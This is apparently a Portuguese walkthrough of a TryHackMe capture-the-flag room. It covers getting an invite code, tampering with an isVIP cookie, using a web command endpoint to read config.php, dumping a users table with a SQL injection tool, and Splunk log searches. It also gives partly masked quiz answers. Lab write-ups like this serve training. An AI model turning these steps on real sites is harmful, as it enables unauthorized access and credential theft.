# Subscribe

Sala: [TryHack3M: Subscribe](https://tryhackme.com/room/subscribe)

Inicie a **Lab Machine** e use a Kali local conectada à VPN. O objetivo é reativar o cadastro e investigar o ataque nos registros do Splunk. Substitua o endereço abaixo pelo IP mostrado na sua sala:

```bash
export IP=<IP_DA_SALA>
nmap -Pn -sT -sV -p22,80,8000,8089,40009 "$IP"
```

## Tarefa 1, pergunta 1 - I have successfully started the machine.

Confirme que o IP da Lab Machine responde na porta 80 e que a página inicial abre antes de marcar a tarefa de início.

Resposta: sem entrada; clique em **Check**.

## Tarefa 1, pergunta 2 - What is the invite code for the hackme.thm website?

Abra a página principal e a tela `/sign_up.php`. O JavaScript `/js/invite.js` mostra que o código de convite é pedido por POST a `/inviteCode1337HM.php` quando o domínio é `capture3millionsubscribers.thm`. Faça a requisição com esse `Host`, `Origin` e `Referer`:

```bash
curl -s "http://$IP/js/invite.js"
curl -s -X POST "http://$IP/inviteCode1337HM.php" \
  -H 'Host: capture3millionsubscribers.thm' \
  -H 'Origin: http://capture3millionsubscribers.thm' \
  -H 'Referer: http://capture3millionsubscribers.thm/sign_up.php'
```

O corpo dessa resposta entrega o código usado em `/sign_up.php`.

Resposta: `VkX...`

## Tarefa 1, pergunta 3 - What is the password for the user guest@hackme.thm?

Use o código da pergunta 2 em `/sign_up.php`. A resposta de cadastro exibe as credenciais da conta `guest@hackme.thm`; anote a senha para entrar em `/login.php`.

Resposta: `wed...`

## Tarefa 1, pergunta 4 - What is the secure token for accessing the admin panel?

Depois do login, o servidor define o cookie `isVIP=false`. A aplicação usa esse valor para controlar o acesso à sala de treinamento avançado. Altere-o para `true` apenas na sua sessão de teste e visite `/advanced_red_teaming.php`. O código da página revela um iframe apontando para `/BBF813FA941496FCE961EBA46D754FF3.php`. Seu terminal envia comandos ao endpoint `/run_machine_hackme.php`.

Execute primeiro `whoami` e `ls`, depois leia `config.php`:

```bash
curl -sG "http://$IP/run_machine_hackme.php" \
  -H 'Host: hackme.thm' --data-urlencode 'command=whoami'
curl -sG "http://$IP/run_machine_hackme.php" \
  -H 'Host: hackme.thm' --data-urlencode 'command=ls'
curl -sG "http://$IP/run_machine_hackme.php" \
  -H 'Host: hackme.thm' --data-urlencode 'command=cat config.php'
```

O conteúdo de `config.php` informa o token e o endereço do painel administrativo na porta 40009. Copie o token exato para a quarta pergunta.

Resposta: `ACC...`

## Tarefa 1, pergunta 5 - What is the flag value after enabling the registration feature and getting 3M subscribers on the platform?

Acesse `/public/html/login.php` no painel da porta 40009 e envie o token da pergunta 4. A segunda tela usa `/api/login.php` para autenticar o administrador. Antes de escolher o utilitário de SQL injection, consulte no Splunk o campo `user_agent` com `index=* | stats count by user_agent`; o nome do utilitário aparece nos eventos do ataque. Use-o para testar a entrada `username` e enumerar a tabela `users` do banco `hackme`. Uma requisição de exemplo para salvar em `login.req`:

```http
POST /api/login.php HTTP/1.1
Host: admin1337special.hackme.thm:40009
Content-Type: application/json

{"username":"admin","password":"test"}
```

Associe `admin1337special.hackme.thm` ao IP da sala em `/etc/hosts`. Defina o caminho do utilitário identificado no log e execute:

```bash
FERRAMENTA_SQLI='<EXECUTAVEL_DO_UTILITARIO_IDENTIFICADO>'
"$FERRAMENTA_SQLI" -r login.req -p username --batch -D hackme -T users --dump
```

Entre no painel com a conta `admin` recuperada. Em **Manage Registrations**, selecione **Sign up** e clique em **Set Options**. Ao voltar à página principal, o redirecionamento para `fireworks10123123bb11210231/index.php` mostra a flag.

Resposta: `Try...`

## Preparação: investigar o ataque no Splunk

Abra `http://<IP_DA_SALA>:8000`, entre com as credenciais fornecidas na tarefa e ajuste o período para **All time**. Estas buscas SPL revelam, respectivamente, o volume total, os agentes HTTP, o IP associado ao agente suspeito e a quantidade de eventos desse IP:

```spl
index=* | stats count
index=* | stats count by user_agent
index=* user_agent="<USER_AGENT_IDENTIFICADO>" | stats count by source_ip
index=* source_ip="<IP_ENCONTRADO>" | stats count
```

Inspecione também os eventos do IP, especialmente as requisições de login e os campos com o payload SQL. O nome da tabela consultada pelo invasor aparece na consulta extraída dos registros; não confunda essa tabela com a tabela `users` do banco administrativo usada na recuperação do painel.

```spl
index=* source_ip="<IP_ENCONTRADO>" | table _time uri _raw
```

## Tarefa 1, pergunta 6 - How many logs are ingested in the Splunk instance?

Defina o período **All time** e execute `index=* | stats count`. O número de todos os eventos indexados é a resposta.

Resposta: `105...`

## Tarefa 1, pergunta 7 - What is the web hacking tool used by the attacker to exploit the vulnerability on the website?

Execute `index=* | stats count by user_agent` e identifique o agente HTTP usado repetidamente nas tentativas de SQL injection, distinto dos navegadores comuns. Leia o nome do utilitário.

Resposta: `sql...`

## Tarefa 1, pergunta 8 - How many total events were observed related to the attack?

Filtre `user_agent` pelo utilitário da pergunta 7 e execute `stats count` sem restringir um IP. Esse total representa os eventos ligados à ferramenta do ataque.

Resposta: `1...`

## Tarefa 1, pergunta 9 - What is the observed IP address of the attacker?

Na mesma busca filtrada pelo `user_agent` suspeito, use `stats count by source_ip`. O endereço associado à sequência maliciosa é o IP pedido.

Resposta: `83....`

## Tarefa 1, pergunta 10 - How many events were observed from the attacker’s IP?

Filtre `source_ip` pelo endereço da pergunta 9, sem filtro adicional de agente, e execute `stats count`. Leia o total desse IP.

Resposta: `1...`

## Tarefa 1, pergunta 11 - What is the table used by the attacker to execute the attack?

Na busca `index=* source_ip="<IP_ENCONTRADO>" | table _time uri _raw`, abra os pedidos que carregam SQL injection e leia o nome da tabela consultada pelo atacante. Ela não é necessariamente a tabela `users` usada para recuperar o painel.

Resposta: `Try...`

## Tarefa 1, pergunta 12 - I have successfully completed the room.

Após validar as respostas anteriores e confirmar a conclusão da sala, marque a tarefa final na interface.

Resposta: sem entrada; clique em **Check**.

## Arquivos auxiliares

Este guia não exige arquivos auxiliares do repositório.

[Voltar à série](README.md)
